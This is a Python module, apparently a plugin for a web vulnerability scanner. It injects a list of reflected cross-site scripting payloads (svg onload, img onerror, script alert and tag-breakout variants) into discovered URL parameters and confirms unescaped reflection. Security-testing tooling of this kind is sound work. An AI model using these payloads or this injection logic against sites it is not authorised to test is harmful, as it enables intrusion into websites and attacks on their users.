import random
import re
import string
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 60

SAFE_TAGS = ("textarea", "noscript", "style", "xmp", "plaintext", "title")

# {ID} becomes a unique token per probe
PAYLOADS = [
    '"><svg onload=alert(/{ID}/)>',
    "'><img src=x onerror=alert(/{ID}/)>",
    "<script>/*{ID}*/alert(1)</script>",
    "</textarea><svg onload=alert(/{ID}/)>",
    "</title><svg onload=alert(/{ID}/)>",
    "</noscript><svg onload=alert(/{ID}/)>",
]


@Module(dependencies=["parameter-discovery", "reflected-parameters"],
        description="Injects real XSS payloads into query/body/header positions and confirms unescaped reflection outside safe tags",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def XssConfirm(target, context):
    Tasks = [(Position, Template)
             for Position in inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
             for Template in PAYLOADS]
    if not Tasks:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 30)) as Pool:
        Futures = {Pool.submit(Probe, Position, Template, context.rate): Position for Position, Template in Tasks}
        for Future in as_completed(Futures):
            Position = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Payload = Future.result()
            except Exception:
                continue
            if Payload:
                Seen.add(Key)
                Findings.append(Finding(
                    f"Confirmed reflected XSS: {Position.label}", Url, severity="high",
                    module="xss-confirm",
                    evidence=f"Payload reflected unescaped outside safe tags: {Payload}"))
    return Findings


def Probe(position, template, rate):
    Token = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    Payload = template.replace("{ID}", Token)
    Response = position.Send(http, Payload, timeout=8, rate=rate)
    if not Response.status or Payload not in Response.text:
        return None
    if AllOccurrencesSafe(Response.text, Payload):
        return None
    return Payload


def AllOccurrencesSafe(body, payload):
    # True only if every raw occurrence of `payload` falls inside a safe tag
    Ranges = SafeRanges(body)
    Start = 0
    Found = False
    while True:
        Index = body.find(payload, Start)
        if Index == -1:
            break
        Found = True
        if not any(Low <= Index < High for Low, High in Ranges):
            return False
        Start = Index + len(payload)
    return Found


def SafeRanges(body):
    Ranges = []
    for Tag in SAFE_TAGS:
        for Match in re.finditer(rf"<{Tag}\b[^>]*>", body, re.I):
            CloseMatch = re.search(rf"</{Tag}\s*>", body[Match.end():Match.end() + 20000], re.I)
            End = Match.end() + CloseMatch.end() if CloseMatch else len(body)
            Ranges.append((Match.start(), End))
            if len(Ranges) > 2000:
                return Ranges
    return Ranges


def ParameterUrls(context, host):
    Seen, Out = set(), []
    # Reflected params first so they land within the position cap
    Urls = context.Assets(kind="reflected_param", source=host) \
        + context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
